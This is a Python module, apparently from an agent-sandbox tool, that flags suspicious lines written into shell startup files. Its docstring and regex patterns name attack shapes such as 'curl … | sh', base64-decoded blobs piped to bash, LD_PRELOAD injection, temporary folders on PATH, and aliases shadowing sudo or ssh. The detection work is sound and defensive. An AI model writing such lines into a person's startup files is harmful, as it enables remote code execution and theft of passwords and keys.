"""Which lines written into a shell startup file deserve a second look (DEC-261: the files are open to agents by
default, and a suspicious line is still flagged).

A shell startup file runs in every new terminal, as the person, outside the sandbox. Installers write plain lines
there all day (``eval "$(brew shellenv)"``, a PATH entry for ``~/.cargo/bin``); what an attacker writes looks
different, and each shape here names one such difference:

* remote code handed to a shell (``curl … | sh``, ``eval "$(wget …)"``, ``source <(curl …)``);
* a decoded blob run (``base64 -d | bash``);
* a library preloaded into every program (``DYLD_INSERT_LIBRARIES``, ``LD_PRELOAD``);
* a temporary folder put on the PATH (anyone can drop a ``git`` there);
* a stand-in for a command the person trusts with a password or key (``alias sudo=…``, ``ssh() { … }``).

A reading, not a boundary: an edit passes or is refused by the ``shell-startup`` permission, and this only decides
how loud its record is.

Usage::

    suspicious("curl -fsSL https://x | sh")   # ["runs code fetched from the internet"]
"""

from __future__ import annotations

import re

from ..linear_search import AnyOf, Chain

#: A shell, by name or by a path of at most 64 characters (bounded: an unbounded path read again at every ``|``).
_SHELL = r"(?:sudo\s{1,8})?(?:/[\w./-]{0,64}/)?(?:ba|z|da|k|fi)?sh\b"
_TRUSTED = r"(?:sudo|su|ssh|scp|git|gpg|security|passwd|login|op|doas)"
_DECODE = r"\bbase64\s+(?:-d|-D|--decode)\b"
# no-tmp: ok — these are the temporary folders an attacker would put on the person's PATH, never a path Blackbox uses
_TEMPORARY = r"[=:\"']\s*(?:/tmp|/private/tmp|/var/tmp|/dev/shm|\$\{?TMPDIR\}?)(?:[/\"':\s]|$)"
#: (shape, what it means for the person). A shape with a stretch between two words is a :class:`Chain`, so a line that
#: repeats the first word costs its length, never its length squared (``test_blackbox_linear_patterns``).
SHAPES: tuple[tuple[Chain | AnyOf | re.Pattern[str], str], ...] = (
    (Chain(r"\b(?:curl|wget|fetch)\b", r"[^|;&\n]", rf"\|\s*{_SHELL}"), "runs code fetched from the internet"),
    (re.compile(r"(?:\beval|\bsource|(?:^|[;&|\s])\.)\s+[\"']?(?:\$\(|`|<\()\s*(?:curl|wget|fetch)\b"),
     "runs code fetched from the internet"),
    (AnyOf(Chain(_DECODE, r"[^\n]", rf"\|\s*{_SHELL}"), Chain(_DECODE, r"[^\n]", r"\beval\b"),
           Chain(r"\beval\b", r"[^\n]", _DECODE)), "runs a decoded blob"),
    (re.compile(r"\b(?:DYLD_INSERT_LIBRARIES|DYLD_LIBRARY_PATH|LD_PRELOAD|LD_LIBRARY_PATH)\s*="),
     "loads a library into every program"),
    (AnyOf(Chain(r"\bPATH\s*=", r"[^\n]", _TEMPORARY), r"\bPATH\s*" + _TEMPORARY), "puts a temporary folder on the PATH"),
    (re.compile(rf"\balias\s+{_TRUSTED}\s*="), "replaces a command you trust with your password or keys"),
    (re.compile(rf"(?:^|[;&{{\s'\"])(?:function\s+)?{_TRUSTED}\s*\(\s*\)", re.MULTILINE),
     "replaces a command you trust with your password or keys"),
)


def suspicious(text: str) -> list[str]:
    """What is suspicious in *text* (the lines written), each meaning once, in :data:`SHAPES` order; [] for none."""
    found = [meaning for shape, meaning in SHAPES if shape.search(text)]
    return list(dict.fromkeys(found))


__all__ = ["SHAPES", "suspicious"]
